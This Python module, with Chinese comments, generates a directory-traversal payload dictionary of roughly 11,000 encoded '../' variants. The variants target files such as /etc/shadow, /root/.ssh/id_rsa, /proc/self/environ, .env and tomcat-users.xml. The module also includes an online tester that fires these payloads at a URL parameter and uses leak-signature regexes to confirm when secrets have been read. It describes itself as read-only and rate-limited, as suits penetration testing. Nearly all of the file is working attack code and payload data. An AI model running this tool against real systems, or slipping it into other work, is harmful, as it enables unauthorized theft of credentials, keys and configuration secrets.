"""路径遍历（Directory Traversal）载荷字典与在线验证器（v6.3）。

字典不是「抄一份 txt」而是**确定性生成**：编码 × 深度 × 目标文件 × 入口前缀
四个维度做笛卡尔积再去重。好处是可审计——每条载荷都能说清「它是怎么来的」，
也能按需裁剪（--encoding / --level / --target），而不是一个 400KB 的黑盒。

规模（默认参数，实测约 1.1 万条，落在 1~2 万区间）：
- 全编码组：16 种编码 × 8 个深度 × 40 个目标文件
- 入口前缀组：9 个 web 根前缀（按 OS 配对）× 3 种核心编码
- 深度加强组：8~16 层回溯 × 16 种编码 × 6 个高价值目标

在线验证只做「读」：命中的判据是响应体里出现已知文件的特征串
（如 /etc/passwd 的 `root:x:0:0:`），不做任何写入，也不外带数据。
"""

from __future__ import annotations

import gzip
import random
import re
from collections import Counter, OrderedDict
from dataclasses import dataclass, field
from pathlib import Path
from typing import Dict, Iterable, Iterator, List, Optional, Sequence, Tuple
from urllib.parse import urlsplit, urlunsplit

# ── 编码矩阵：(key, (单元串, 说明)) ──
ENCODINGS: "OrderedDict[str, Tuple[str, str]]" = OrderedDict([
    ("raw_slash", ("../", "原始斜杠")),
    ("raw_backslash", ("..\\", "原始反斜杠（Windows）")),
    ("url_lower", ("%2e%2e%2f", "URL 编码小写")),
    ("url_upper", ("%2E%2E%2F", "URL 编码大写")),
    ("url_double", ("%252e%252e%252f", "双重 URL 编码")),
    ("url_triple", ("%25252e%25252e%25252f", "三重 URL 编码")),
    ("url_mixed", (".%2e/", "半编码")),
    ("url_slash_only", ("..%2f", "仅编码斜杠")),
    ("url_backslash", ("..%5c", "编码反斜杠")),
    ("utf8_overlong", ("%c0%ae%c0%ae%c0%af", "UTF-8 超长编码")),
    ("utf8_overlong2", ("%e0%80%ae%e0%80%ae%e0%80%af", "UTF-8 超长编码(长形)")),
    ("utf16_pct", ("%u002e%u002e%u002f", "IIS %u 编码")),
    ("utf16_wide", ("%uff0e%uff0e%uff0f", "全角点号")),
    ("dot_truncation", ("....//", "点点斜杠过滤绕过")),
    ("nested_dot", ("..././", "嵌套点点")),
    ("semicolon", ("..;/", "分号路径参数绕过")),
    ("url_semicolon", ("..%3b/", "编码分号绕过")),
    ("path_param", ("..%3b/.%2e/", "路径参数 + 半编码")),
])

CORE_ENCODINGS: Tuple[str, ...] = ("raw_slash", "url_lower", "url_double")

# ── 目标文件：(路径, 所属 OS, 特征键) ──
LINUX_TARGETS: Tuple[Tuple[str, str], ...] = (
    ("/etc/passwd", "etc_passwd"),
    ("/etc/shadow", "etc_shadow"),
    ("/etc/group", "etc_group"),
    ("/etc/hosts", "hosts_file"),
    ("/etc/hostname", "etc_hostname"),
    ("/etc/issue", "etc_issue"),
    ("/etc/crontab", "crontab"),
    ("/etc/ssh/sshd_config", "sshd_config"),
    ("/etc/mysql/my.cnf", "my_cnf"),
    ("/etc/my.cnf", "my_cnf"),
    ("/etc/redis.conf", "redis_conf"),
    ("/etc/php.ini", "php_ini"),
    ("/etc/nginx/nginx.conf", "nginx_conf"),
    ("/etc/apache2/apache2.conf", "apache_conf"),
    ("/etc/httpd/conf/httpd.conf", "apache_conf"),
    ("/etc/services", "etc_services"),
    ("/etc/resolv.conf", "resolv_conf"),
    ("/root/.ssh/id_rsa", "ssh_key"),
    ("/root/.bash_history", "bash_history"),
    ("/root/.mysql_history", "mysql_history"),
    ("/proc/self/environ", "proc_environ"),
    ("/proc/self/cmdline", "proc_cmdline"),
    ("/proc/self/mountinfo", "proc_mountinfo"),
    ("/proc/self/status", "proc_status"),
    ("/proc/version", "proc_version"),
    ("/var/log/auth.log", "var_log_auth"),
    ("/var/log/secure", "var_log_auth"),
    ("/var/log/nginx/access.log", "nginx_access_log"),
    ("/var/www/html/index.php", "php_source"),
    ("/var/www/html/WEB-INF/web.xml", "web_xml"),
    ("/var/www/html/.env", "env_file"),
    ("/var/www/html/.git/config", "git_config"),
    ("/var/www/html/.htaccess", "htaccess"),
    ("/usr/local/tomcat/conf/server.xml", "server_xml"),
    ("/usr/local/tomcat/conf/tomcat-users.xml", "tomcat_users"),
    ("/home/wwwroot/.env", "env_file"),
    ("/opt/app/config/application.yml", "spring_config"),
    ("/opt/app/config/application.properties", "spring_properties"),
)

WINDOWS_TARGETS: Tuple[Tuple[str, str], ...] = (
    ("\\windows\\win.ini", "win_ini"),
    ("\\windows\\system.ini", "system_ini"),
    ("\\boot.ini", "boot_ini"),
    ("\\windows\\system32\\drivers\\etc\\hosts", "hosts_file"),
    ("\\inetpub\\wwwroot\\web.config", "web_config"),
    ("\\windows\\system32\\inetsrv\\config\\applicationHost.config", "apphost_config"),
    ("\\windows\\php.ini", "php_ini"),
    ("\\windows\\my.ini", "my_cnf"),
    ("\\windows\\system32\\license.txt", "license_txt"),
    ("\\windows\\debug\\netlog.txt", "netlog"),
)

# ── web 根前缀（按 OS 配对，避免 linux 目录 + windows 目标这种噪音组合） ──
LINUX_PREFIXES: Tuple[str, ...] = (
    "/var/www/html/",
    "/usr/local/tomcat/webapps/ROOT/",
    "/var/www/html/static/",
    "/opt/app/",
    "/home/www/",
    "/srv/http/",
)
WINDOWS_PREFIXES: Tuple[str, ...] = (
    "C:\\inetpub\\wwwroot\\",
    "C:\\Program Files\\Apache Group\\Apache\\htdocs\\",
    "D:\\wwwroot\\",
)

DEEP_LEVELS: Tuple[int, ...] = tuple(range(9, 17))
DEEP_TARGET_KEYS: Tuple[str, ...] = (
    "/etc/passwd", "/etc/shadow", "/root/.ssh/id_rsa",
    "/proc/self/environ", "\\windows\\win.ini", "\\boot.ini",
)

# ── 泄露特征：只认「不可能出现在正常业务响应里」的强特征 ──
LEAK_MARKERS: "OrderedDict[str, Tuple[str, str]]" = OrderedDict([
    ("etc_passwd", (r"root:[x*!]?:0:0:", "/etc/passwd 账户行")),
    ("etc_shadow", (r"root:\$[0-9a-z]{1,3}\$", "/etc/shadow 口令散列")),
    ("etc_group", (r"(?:^|\n)(?:root|daemon|bin|sys):[x*]?:\d+:", "/etc/group 组行")),
    ("etc_issue", (r"(?:Ubuntu|Debian|CentOS|Red Hat|Kylin|openEuler)", "发行版标识")),
    ("etc_services", (r"(?:^|\n)(?:http|https|ssh|ftp)\s+\d+/(?:tcp|udp)", "/etc/services 服务端口表")),
    ("resolv_conf", (r"(?:^|\n)\s*nameserver\s+\d+\.\d+\.\d+\.\d+", "/etc/resolv.conf 域名服务器")),
    ("proc_environ", (r"(?:^|[\x00\W])(?:PATH|HOME|PWD|SHELL|USER)=\S", "/proc/self/environ 进程环境变量")),
    ("proc_cmdline", (r"(?:-D\w+=|(?:java|python\d?|node|mysqld|nginx)\x00)", "/proc/self/cmdline 启动命令")),
    ("proc_mountinfo", (r"\d+\s+\d+\s+\d+:\d+\s+/\S*\s+\S+\s+rw", "/proc/self/mountinfo 挂载表")),
    ("proc_status", (r"(?:^|\n)Name:\s*\w+|Uid:\s*\d+\s+\d+", "/proc/self/status 进程状态")),
    ("proc_version", (r"Linux version \d+\.\d+\.\d+", "内核版本")),
    ("ssh_key", (r"-----BEGIN (?:RSA |OPENSSH |EC |DSA |PRIVATE )*PRIVATE KEY-----", "SSH 私钥")),
    ("bash_history", (r"(?:^|\n)(?:cd |ls |cat |sudo |ssh |wget |curl )\S", "bash 历史命令")),
    ("mysql_history", (r"(?:^|\n)(?:select|SELECT|show |SHOW |insert )", "MySQL 历史命令")),
    ("var_log_auth", (r"(?:sshd|sudo|su|systemd-logind)\[\d+\]:", "认证日志行")),
    ("nginx_access_log", (r"\d+\.\d+\.\d+\.\d+ - - \[[^\]]+\] \"(?:GET|POST)", "Nginx 访问日志")),
    ("env_file", (r"(?:^|\n)[A-Z][A-Z0-9_]{2,}\s*=\s*\S+", ".env 配置键值")),
    ("git_config", (r"\[core\]|\[remote \"origin\"\]", ".git/config 仓库配置")),
    ("htaccess", (r"(?:^|\n)\s*(?:RewriteEngine|AuthUserFile|Options)\b", ".htaccess 规则")),
    ("web_xml", (r"<(?:web-app|servlet|servlet-mapping)\b", "web.xml 描述符")),
    ("server_xml", (r"<Server\b|<\?xml[^>]*>\s*<Server", "Tomcat server.xml")),
    ("tomcat_users", (r"<user\s+[^>]*password=", "Tomcat 管理账号")),
    ("spring_config", (r"(?:^|\n)\s*(?:spring:|server:)\s*$", "Spring 配置")),
    ("spring_properties", (r"(?:^|\n)\s*spring\.datasource\.", "Spring 数据源配置")),
    ("php_ini", (r"(?:^|\n)\s*(?:engine|memory_limit|display_errors)\s*=", "php.ini 配置")),
    ("my_cnf", (r"(?:^|\n)\s*\[mysqld\]", "MySQL 配置段")),
    ("redis_conf", (r"(?:^|\n)\s*(?:requirepass|maxmemory|daemonize)\s", "Redis 配置")),
    ("sshd_config", (r"(?:^|\n)\s*(?:PermitRootLogin|PasswordAuthentication)\s", "SSH 服务配置")),
    ("nginx_conf", (r"(?:^|\n)\s*(?:worker_processes|http\s*\{)", "Nginx 配置")),
    ("apache_conf", (r"(?:^|\n)\s*(?:ServerRoot|DocumentRoot|LoadModule)\b", "Apache 配置")),
    ("crontab", (r"(?:^|\n)\s*(?:\*/\d+|\d+)\s+\*\s+\*\s+\*\s+\*", "计划任务")),
    ("php_source", (r"<\?php", "PHP 源码")),
    ("hosts_file", (r"127\.0\.0\.1\s+localhost|::1\s+localhost", "hosts 文件")),
    ("win_ini", (r"\[(?:fonts|extensions|mci extensions|Mail|Windows)\]", "win.ini 段")),
    ("system_ini", (r"\[(?:boot|386Enh|drivers|mci)\]", "system.ini 段")),
    ("boot_ini", (r"\[boot loader\]", "boot.ini 引导项")),
    ("web_config", (r"<configuration>[\s\S]{0,400}<system\.web", "IIS web.config")),
    ("apphost_config", (r"<applicationHost>|<system\.applicationHost>", "IIS applicationHost.config")),
    ("license_txt", (r"(?:Microsoft|Windows)\(R\)", "Windows 许可文本")),
    ("netlog", (r"(?:netlog|Network Log)", "网络日志")),
    ("generic_error_leak", (r"(?:java\.io\.FileNotFoundException|No such file or directory:?\s*/|root directory)", "文件系统路径报错")),
    # 弱特征放最后：整篇只有一个主机名时才算（否则任何单行字母串都会命中）
    ("etc_hostname", (r"\A\s*[a-zA-Z0-9][a-zA-Z0-9.\-]{2,60}\s*\Z", "/etc/hostname 主机名")),
])


@dataclass(frozen=True)
class TraversalPayload:
    """一条带来源元数据的载荷（word 是最终要发出去的字符串）。"""

    word: str
    encoding: str
    level: int
    target: str
    marker_key: str
    os: str = "linux"

    def to_dict(self) -> Dict[str, object]:
        return {
            "word": self.word,
            "encoding": self.encoding,
            "level": self.level,
            "target": self.target,
            "marker_key": self.marker_key,
            "os": self.os,
        }


@dataclass
class WordlistStats:
    total: int = 0
    by_encoding: Dict[str, int] = field(default_factory=dict)
    by_os: Dict[str, int] = field(default_factory=dict)
    by_level: Dict[str, int] = field(default_factory=dict)
    unique_targets: int = 0

    def to_dict(self) -> Dict[str, object]:
        return {
            "total": self.total,
            "by_encoding": dict(self.by_encoding),
            "by_os": dict(self.by_os),
            "by_level": dict(sorted(self.by_level.items(), key=lambda kv: int(kv[0]))),
            "unique_targets": self.unique_targets,
        }


def _units(encoding: str, level: int) -> str:
    unit, _ = ENCODINGS[encoding]
    return unit * level


def _join(seq: str, target: str) -> str:
    """拼回溯序列与目标路径：两者都有分隔符时只保留一个。

    `../` + `/etc/passwd` 直接相加会得到 `..//etc/passwd`——多数服务器能处理，
    但它是噪音：真正有效的形态是 `../etc/passwd`。字典干净一点，
    线上请求预算才花在有效载荷上。
    """
    if seq and target and seq[-1] in "/\\" and target[0] in "/\\":
        return seq + target[1:]
    return seq + target


def iter_traversal_payloads(
    *,
    encodings: Optional[Sequence[str]] = None,
    levels: Optional[Sequence[int]] = None,
    targets: Optional[Sequence[str]] = None,
    os_filter: Optional[str] = None,
    include_prefixes: bool = True,
    include_deep: Optional[bool] = None,
) -> Iterator[TraversalPayload]:
    """确定性地产出全部载荷（顺序固定：编码 → 深度 → 目标）。

    ``include_deep`` 缺省随 ``levels`` 走：显式指定深度时不再追加 9~16 层，
    否则 ``--level 1,2`` 会诡异地仍然吐出深回溯载荷。
    """
    encoding_keys = [e for e in (encodings or list(ENCODINGS)) if e in ENCODINGS]
    base_levels = list(levels or range(1, 9))
    if include_deep is None:
        include_deep = levels is None

    linux = list(LINUX_TARGETS)
    windows = list(WINDOWS_TARGETS)
    if targets:
        wanted = set(targets)
        linux = [t for t in linux if t[0] in wanted]
        windows = [t for t in windows if t[0] in wanted]
    if os_filter == "linux":
        windows = []
    elif os_filter == "windows":
        linux = []

    seen: set = set()

    def emit(word: str, encoding: str, level: int, target: str, marker: str, os_name: str):
        if word in seen:
            return None
        seen.add(word)
        return TraversalPayload(word, encoding, level, target, marker, os_name)

    # 组 1/2：裸载荷 + 入口前缀（同 OS 配对）
    for os_name, table, prefixes in (
        ("linux", linux, LINUX_PREFIXES),
        ("windows", windows, WINDOWS_PREFIXES),
    ):
        for encoding in encoding_keys:
            for level in base_levels:
                seq = _units(encoding, level)
                for path, marker in table:
                    item = emit(_join(seq, path), encoding, level, path, marker, os_name)
                    if item:
                        yield item

    if include_prefixes:
        for os_name, table, prefixes in (
            ("linux", linux, LINUX_PREFIXES),
            ("windows", windows, WINDOWS_PREFIXES),
        ):
            for prefix in prefixes:
                for encoding in CORE_ENCODINGS:
                    if encoding not in encoding_keys:
                        continue
                    for level in base_levels:
                        seq = _units(encoding, level)
                        for path, marker in table:
                            word = prefix + _join(seq, path).lstrip("/\\")
                            item = emit(word, f"{encoding}+prefix", level, path, marker, os_name)
                            if item:
                                yield item

    # 组 3：超深回溯（多数过滤只数前几层）
    if include_deep:
        deep_targets = [t for t in (*linux, *windows) if t[0] in DEEP_TARGET_KEYS]
        for encoding in encoding_keys:
            for level in DEEP_LEVELS:
                seq = _units(encoding, level)
                for path, marker in deep_targets:
                    os_name = "windows" if path.startswith("\\") else "linux"
                    item = emit(_join(seq, path), encoding, level, path, marker, os_name)
                    if item:
                        yield item


def build_traversal_wordlist(**kwargs) -> List[str]:
    """只要载荷字符串（供导出到其他工具）。"""
    return [item.word for item in iter_traversal_payloads(**kwargs)]


def wordlist_stats(payloads: Optional[Iterable[TraversalPayload]] = None, **kwargs) -> WordlistStats:
    items = list(payloads) if payloads is not None else list(iter_traversal_payloads(**kwargs))
    return WordlistStats(
        total=len(items),
        by_encoding=dict(Counter(i.encoding for i in items)),
        by_os=dict(Counter(i.os for i in items)),
        by_level={str(k): v for k, v in Counter(i.level for i in items).items()},
        unique_targets=len({i.target for i in items}),
    )


# ── 在线验证 ──

@dataclass
class TraversalHit:
    payload: str
    url: str
    status: int
    marker: str
    marker_desc: str
    evidence: str
    target: str = ""
    encoding: str = ""
    level: int = 0

    def to_dict(self) -> Dict[str, object]:
        return {
            "payload": self.payload,
            "url": self.url,
            "status": self.status,
            "marker": self.marker,
            "marker_desc": self.marker_desc,
            "evidence": self.evidence,
            "target": self.target,
            "encoding": self.encoding,
            "level": self.level,
        }


@dataclass
class TraversalResult:
    hits: List[TraversalHit] = field(default_factory=list)
    tested: int = 0
    baseline_status: int = 0
    baseline_len: int = 0
    stopped_reason: str = ""
    first_hit_at: int = 0

    def to_dict(self) -> Dict[str, object]:
        return {
            "vulnerable": bool(self.hits),
            "tested": self.tested,
            "baseline_status": self.baseline_status,
            "baseline_len": self.baseline_len,
            "stopped_reason": self.stopped_reason,
            "first_hit_at": self.first_hit_at,
            "hits": [h.to_dict() for h in self.hits],
        }


def detect_leak(body: str) -> Optional[Tuple[str, str, str]]:
    """返回 (marker_key, 说明, 证据片段)；无命中返回 None。"""
    if not body:
        return None
    for key, (pattern, desc) in LEAK_MARKERS.items():
        match = re.search(pattern, body, re.MULTILINE)
        if match:
            start = max(0, match.start() - 40)
            snippet = body[start: match.end() + 60].replace("\n", " ").strip()
            return key, desc, snippet[:200]
    return None


def _set_param(url: str, param: str, value: str) -> str:
    """把 value 原样塞进查询参数（word 里已含编码，不能再编码一次）。"""
    parts = urlsplit(url)
    query = parts.query
    pairs = [p for p in query.split("&") if p] if query else []
    replaced = False
    for idx, pair in enumerate(pairs):
        name, _, _ = pair.partition("=")
        if name == param:
            pairs[idx] = f"{name}={value}"
            replaced = True
    if not replaced:
        pairs.append(f"{param}={value}")
    return urlunsplit((parts.scheme, parts.netloc, parts.path, "&".join(pairs), parts.fragment))


class TraversalTester:
    """在线路径遍历验证器（只读、限速、按特征命中即停）。"""

    def __init__(self, probe, *, on_hit=None) -> None:
        self.probe = probe
        self.on_hit = on_hit

    def run(
        self,
        url: str,
        param: str = "file",
        payloads: Optional[Iterable[TraversalPayload]] = None,
        *,
        max_requests: Optional[int] = None,
        stop_after_hits: int = 1,
        baseline_token: str = "fpsentinel_baseline_9d3f",
        progress=None,
    ) -> TraversalResult:
        budget = max_requests if max_requests is not None else getattr(self.probe, "max_requests", 200)
        items = list(payloads) if payloads is not None else list(iter_traversal_payloads())
        result = TraversalResult()

        base_resp = self.probe.get(_set_param(url, param, baseline_token))
        result.baseline_status = base_resp.status
        result.baseline_len = base_resp.body_len
        baseline_body = base_resp.body or ""
        baseline_marker = detect_leak(baseline_body)
        if baseline_marker:
            result.stopped_reason = (
                f"基线响应本身已命中特征（{baseline_marker[1]}），"
                "疑似站点统一报错页夹带文件内容，需人工确认后再测"
            )
            return result

        hit_targets: set = set()
        for index, item in enumerate(items):
            if getattr(self.probe, "budget_left", budget) <= 0:
                result.stopped_reason = "请求预算用尽（--max-requests）"
                break
            if result.tested >= budget:
                result.stopped_reason = f"达到本次请求上限 {budget}"
                break
            if item.target in hit_targets:
                continue

            resp = self.probe.get(_set_param(url, param, item.word))
            result.tested += 1
            if progress is not None:
                progress(index, len(items), result)

            if resp.error or resp.status != 200:
                continue
            leak = detect_leak(resp.body)
            if not leak:
                continue
            key, desc, evidence = leak
            # 长度与基线完全一致时，更可能是公共报错页而非真实读取
            if result.baseline_status == 200 and resp.body_len == result.baseline_len:
                continue
            hit_targets.add(item.target)
            hit = TraversalHit(
                payload=item.word,
                url=_set_param(url, param, item.word),
                status=resp.status,
                marker=key,
                marker_desc=desc,
                evidence=evidence,
                target=item.target,
                encoding=item.encoding,
                level=item.level,
            )
            result.hits.append(hit)
            if not result.first_hit_at:
                result.first_hit_at = result.tested
            if self.on_hit is not None:
                self.on_hit(hit)
            if len(result.hits) >= stop_after_hits:
                result.stopped_reason = f"已命中 {len(result.hits)} 个目标文件，按策略停止"
                break
        if not result.stopped_reason:
            result.stopped_reason = "全部载荷已测完，未命中"
        return result

    def triage_payloads(
        self, *, limit: int = 120, seed: int = 42, levels: Sequence[int] = (3, 5, 6, 7)
    ) -> List[TraversalPayload]:
        """分诊采样：每个（编码 × 目标）取中位深度，控制在线请求量。"""
        pool = [
            item for item in iter_traversal_payloads()
            if item.level in levels and "+prefix" not in item.encoding
        ]
        if len(pool) <= limit:
            return pool
        rng = random.Random(seed)
        rng.shuffle(pool)
        return pool[:limit]


def shipped_wordlist_path() -> Optional[str]:
    """随包发布的字典文件（.txt.gz）。缺失时返回 None，调用方回退到生成器。"""
    candidate = Path(__file__).resolve().parent.parent / "data" / "traversal_payloads.txt.gz"
    return str(candidate) if candidate.is_file() else None


def load_wordlist(path: Optional[str] = None) -> List[str]:
    """读取字典：显式路径优先 → 随包文件 → 现场生成。

    随包文件的意义：其他工具（dirsearch / Burp / 自研脚本）需要一个**稳定的**
    纯文本字典；生成器保证它可重建，两者一致性由单测把关。
    """
    target = path or shipped_wordlist_path()
    if target and Path(target).is_file():
        if target.endswith(".gz"):
            with gzip.open(target, "rt", encoding="utf-8") as handle:
                return [line.strip() for line in handle if line.strip()]
        return [
            line.strip()
            for line in Path(target).read_text(encoding="utf-8").splitlines()
            if line.strip()
        ]
    return build_traversal_wordlist()


def export_shipped_wordlist(path: Optional[str] = None) -> str:
    """把当前生成器产物写成随包 gz 文件，返回写入路径。"""
    target = path or str(
        Path(__file__).resolve().parent.parent / "data" / "traversal_payloads.txt.gz"
    )
    Path(target).parent.mkdir(parents=True, exist_ok=True)
    words = build_traversal_wordlist()
    payload = chr(10).join(words) + chr(10)
    with gzip.open(target, "wt", encoding="utf-8", newline=chr(10)) as handle:
        handle.write(payload)
    return target


def write_wordlist(path: str, payloads: Optional[Iterable[str]] = None, **kwargs) -> int:
    """把字典写到文件（每行一条），返回条数。"""
    words = list(payloads) if payloads is not None else build_traversal_wordlist(**kwargs)
    with open(path, "w", encoding="utf-8", newline="\n") as handle:
        for word in words:
            handle.write(word + "\n")
    return len(words)


__all__ = [
    "CORE_ENCODINGS",
    "DEEP_LEVELS",
    "ENCODINGS",
    "LEAK_MARKERS",
    "LINUX_TARGETS",
    "WINDOWS_TARGETS",
    "TraversalHit",
    "TraversalPayload",
    "TraversalResult",
    "TraversalTester",
    "WordlistStats",
    "build_traversal_wordlist",
    "detect_leak",
    "export_shipped_wordlist",
    "iter_traversal_payloads",
    "load_wordlist",
    "shipped_wordlist_path",
    "wordlist_stats",
    "write_wordlist",
]
